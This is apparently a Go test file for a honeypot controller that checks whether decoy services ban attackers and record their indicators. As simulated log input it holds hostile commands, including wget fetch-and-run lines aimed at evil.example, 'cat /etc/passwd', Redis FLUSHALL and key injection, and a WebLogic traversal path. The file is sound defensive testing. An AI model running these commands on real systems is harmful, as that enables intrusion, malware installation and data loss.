package main

import (
	"fmt"
	"testing"
	"time"
)

func shellLine(status, cmd string) string {
	return `{"event":{"Protocol":"SSH","SourceIp":"5.5.5.5","Status":"` + status + `","ID":"s1","Command":"` + cmd + `","CommandOutput":"ok"}}`
}

func TestMissDoesNotProfile(t *testing.T) {
	b := testBrain(t)
	feed, xp := len(b.S.Feed), b.game().XP
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"miss","ip":"9.9.9.9","action":"path","detail":"/phpmyadmin/"}`)
	if b.wk.Misses["/phpmyadmin/"] != 1 {
		t.Fatalf("miss not counted: %v", b.wk.Misses)
	}
	if b.findProfile("9.9.9.9") != nil {
		t.Fatal("a miss created a profile")
	}
	if len(b.S.Feed) != feed || b.game().XP != xp {
		t.Fatal("a miss reached the feed or the game")
	}
}

func TestLureHit(t *testing.T) {
	b := testBrain(t)
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"wp","ip":"8.8.4.4","action":"login","detail":"admin / admin (try 1)"}`)
	if tw := b.wk.Traps["wp"]; tw == nil || tw.Hits != 1 {
		t.Fatalf("got %+v", b.wk.Traps)
	}
}

func TestShellSession(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(shellLine("Start", ""))
	b.onShell(shellLine("Interaction", "uname -a"))
	b.onShell(shellLine("Interaction", "cat /etc/passwd"))
	b.onShell(shellLine("End", ""))
	w := b.wk
	if w.Sessions != 1 || len(w.SessionCmds) != 1 || w.SessionCmds[0] != 2 {
		t.Fatalf("sessions %d cmds %v", w.Sessions, w.SessionCmds)
	}
	if w.LastCmds["cat /etc/passwd"] != 1 || w.Cmds["uname -a"] != 1 {
		t.Fatalf("last %v cmds %v", w.LastCmds, w.Cmds)
	}
}

func TestShellDownloadHost(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(shellLine("Start", ""))
	b.onShell(shellLine("Interaction", "wget http://evil.example/x.sh"))
	if b.wk.Samples["host"]["evil.example"] != 1 {
		t.Fatalf("got %v", b.wk.Samples)
	}
}

func TestTarpitSeconds(t *testing.T) {
	b := testBrain(t)
	b.onTarpit("ACCEPT host=7.7.7.7 port=5555 n=1/4096 visit=1 interval=10s")
	b.onTarpit("CLOSE host=7.7.7.7 port=5555 time=42.000 bytes=100 visit=1")
	tw := b.wk.Traps["tarpit"]
	if tw == nil || tw.Hits != 1 || tw.Seconds != 42 || b.wk.Conns != 1 {
		t.Fatalf("got %+v conns %d", tw, b.wk.Conns)
	}
}

func TestTrapBansCountedOnce(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	for i := 0; i < 3; i++ {
		b.banTrap("6.6.6.6", "took a bait file", "bait")
	}
	if got := b.wk.Traps["bait"]; got == nil || got.Bans != 1 || b.wk.Bans != 1 {
		t.Fatalf("trap %+v total %d", got, b.wk.Bans)
	}
}

// Writing to the fake Elasticsearch or Redis bans the writer; reads don't.
func TestLureWriteBans(t *testing.T) {
	writes := []struct{ trap, action, detail string }{
		{"es", "delete", "/customers"},
		{"es", "write", "/read_me/_doc/1"},
		{"redis", "payload", "ssh-rsa AAAA..."},
		{"redis", "set", "crack_back redteam"},
		{"redis", "write", "EVAL return 1 0"},
		{"redis", "del", "DEL backup:billing"},
		{"redis", "flush", "FLUSHALL"},
		{"weblogic", "exploit", "/console/css/%252e%252e%252fconsole.portal"},
		{"pulsar", "upload", "PUT /admin/v2/functions/public/default/fn"},
		{"pulsar", "delete", "/admin/v2/namespaces/public/default"},
		{"pulsar", "write", "POST /admin/v2/clusters/x"},
		{"btc", "heist", "sendtoaddress [bc1qthief9 4.7]"},
		{"btc", "wallet", "dumpprivkey [bc1qmine]"},
		{"smtp", "relay", "spammer@evil.example -> victim@other.example | 87 bytes | cheap pills"},
		{"pop3", "dele", "1"},
		{"imap", "append", "INBOX"},
		{"ftp", "put", "miner.sh (410 bytes)"},
		{"ftp", "del", "/www/index.html"},
		{"ftp", "mkdir", "/www/shells"},
		{"ftp", "get", "/backups/prod-secrets.json"},
		{"adb", "exec", "cd /data/local/tmp && busybox wget http://evil.example/adb -O a"},
		{"adb", "push", "/data/local/tmp/miner"},
	}
	for i, w := range writes {
		b := testBrain(t)
		b.cfg.LureBan = true
		ip := fmt.Sprintf("10.0.0.%d", i+1)
		b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"` + w.trap + `","ip":"` + ip + `","action":"` + w.action + `","detail":"` + w.detail + `"}`)
		waitFor(t, func() bool {
			b.mu.Lock()
			defer b.mu.Unlock()
			return b.wk.Traps[w.trap] != nil && b.wk.Traps[w.trap].Bans == 1
		})
	}
}

func TestLureReadsDoNotBan(t *testing.T) {
	reads := []struct{ trap, action, detail string }{
		{"es", "probe", "GET /"},
		{"es", "list", "indices"},
		{"es", "query", "GET /customers/_search"},
		{"redis", "connect", ""},
		{"redis", "cmd", "KEYS *"},
		{"redis", "probe", "HTTP: OPTIONS / HTTP/1.0"},
		{"weblogic", "probe", "/console"},
		{"pulsar", "probe", "/admin"},
		{"pulsar", "list", "clusters "},
		{"web", "health", "/healthz"},
		{"btc", "probe", "GET /"},
		{"btc", "rpc", "getbalance"},
		{"btc", "unlock", "walletpassphrase [x]"},
		{"smtp", "connect", ""},
		{"smtp", "accept", "cron@backup-office.office.lan -> root@backup-office.office.lan | 42 bytes | report"},
		{"smtp", "vrfy", "root"},
		{"smtp", "login", "backup / hunter2 (try 1)"},
		{"pop3", "connect", ""},
		{"pop3", "login", "backup / hunter2 (try 1)"},
		{"imap", "connect", ""},
		{"imap", "login", "backup / hunter2 (try 1)"},
		{"imap", "fetch", "1 (RFC822)"},
		{"ftp", "connect", ""},
		{"ftp", "login", "backup / hunter2 (try 1)"},
		{"adb", "connect", "host::features=cmd"},
		{"adb", "open", "tcp:5555"},
	}
	b := testBrain(t)
	b.cfg.LureBan = true
	for i, r := range reads {
		ip := fmt.Sprintf("10.0.1.%d", i+1)
		b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"` + r.trap + `","ip":"` + ip + `","action":"` + r.action + `","detail":"` + r.detail + `"}`)
	}
	time.Sleep(80 * time.Millisecond)
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.wk.Bans != 0 {
		t.Fatalf("reads banned someone: %d bans", b.wk.Bans)
	}
	if tw := b.wk.Traps["es"]; tw == nil || tw.Hits != 3 {
		t.Fatalf("es hits not counted: %+v", tw)
	}
}

// An SMTP relay attempt bans; the spammer's credentials land in the profile.
func TestMailRelayBans(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"smtp","ip":"3.4.5.6","action":"login","detail":"backup / hunter2 (try 1)"}`)
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"smtp","ip":"3.4.5.6","action":"relay","detail":"spammer@evil.example -> victim@other.example | 87 bytes | cheap pills"}`)
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Traps["smtp"] != nil && b.wk.Traps["smtp"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	p := b.S.Profiles["3.4.5.6"]
	if p == nil || !p.Tags["spammer"] || p.Logins != 1 {
		t.Fatalf("profile %+v", p)
	}
	if len(p.Passwords) == 0 || p.Passwords[0] != "backup / hunter2" {
		t.Fatalf("passwords %v", p.Passwords)
	}
}

// An ADB shell command bans and its download URL lands in the profile IOCs.
func TestADBExecIOC(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"adb","ip":"3.4.5.8","action":"exec","detail":"cd /data/local/tmp && busybox wget http://evil.example/adb -O a && chmod +x a && ./a"}`)
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Traps["adb"] != nil && b.wk.Traps["adb"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	p := b.S.Profiles["3.4.5.8"]
	if p == nil || !p.Tags["botnet"] {
		t.Fatalf("profile %+v", p)
	}
	found := false
	for _, h := range p.Hosts {
		if h == "evil.example" {
			found = true
		}
	}
	if !found {
		t.Fatalf("host IOC missing in %v", p.Hosts)
	}
}

// An FTP upload bans and the dropped filename lands among the payload IOCs.
func TestFTPPutPayload(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"ftp","ip":"3.4.5.7","action":"put","detail":"miner.sh (410 bytes)"}`)
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Traps["ftp"] != nil && b.wk.Traps["ftp"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	p := b.S.Profiles["3.4.5.7"]
	if p == nil || !p.Tags["dropper"] || len(p.Payloads) == 0 || p.Payloads[0] != "miner.sh" {
		t.Fatalf("profile %+v", p)
	}
}

// WebLogic console brute force bans at the tenth try, like WordPress.
func TestWebLogicBruteForceBan(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	for n := 1; n <= 10; n++ {
		b.onLure(fmt.Sprintf(`{"t":"2026-12-09T10:00:00Z","trap":"weblogic","ip":"5.5.5.5","action":"login","detail":"weblogic / welcome1 (try %d)"}`, n))
	}
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Traps["weblogic"] != nil && b.wk.Traps["weblogic"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	p := b.S.Profiles["5.5.5.5"]
	if p == nil || !p.Tags["hammer"] || p.Logins != 10 {
		t.Fatalf("profile %+v", p)
	}
}

func TestMCPBanAttributed(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	b.onLure(`{"t":"2026-12-09T10:00:00Z","trap":"wp","ip":"4.4.4.4","action":"login","detail":"a / b (try 1)"}`)
	b.onShell(`{"event":{"Protocol":"MCP","SourceIp":"3.3.3.3","Command":"run_shell"}}`)
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Traps["mcp"] != nil && b.wk.Traps["mcp"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	if tw := b.wk.Traps["wp"]; tw != nil && tw.Bans != 0 {
		t.Fatalf("MCP ban counted on wp: %+v", tw)
	}
}

func waitFor(t *testing.T, ok func() bool) {
	t.Helper()
	for i := 0; i < 100; i++ {
		if ok() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatal("condition not met")
}

func directLine(id, cmd string) string {
	return `{"event":{"Protocol":"SSH","SourceIp":"5.5.5.5","Status":"Start","ID":"` + id + `","Command":"` + cmd + `","CommandOutput":"ok","Client":"SSH-2.0-Go"}}`
}

func TestDirectCommandsBanAcrossSessions(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 3
	b.cfg.BanOnSessionEnd = true
	for i, c := range []string{"uname -a", "hostname"} {
		id := fmt.Sprint("d", i)
		b.onShell(directLine(id, c))
		b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"5.5.5.5","Status":"End","ID":"` + id + `"}}`)
	}
	time.Sleep(50 * time.Millisecond)
	b.mu.Lock()
	early := b.wk.Bans
	b.mu.Unlock()
	if early != 0 {
		t.Fatalf("banned after 2 direct commands, threshold 3")
	}
	b.onShell(directLine("d2", "cat /proc/cpuinfo"))
	waitFor(t, func() bool {
		b.mu.Lock()
		defer b.mu.Unlock()
		return b.wk.Bans == 1 && b.wk.Traps["ssh"] != nil && b.wk.Traps["ssh"].Bans == 1
	})
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.wk.Cmds["uname -a"] != 1 || b.wk.Cmds["cat /proc/cpuinfo"] != 1 {
		t.Fatalf("direct commands missing from the weekly report: %v", b.wk.Cmds)
	}
}
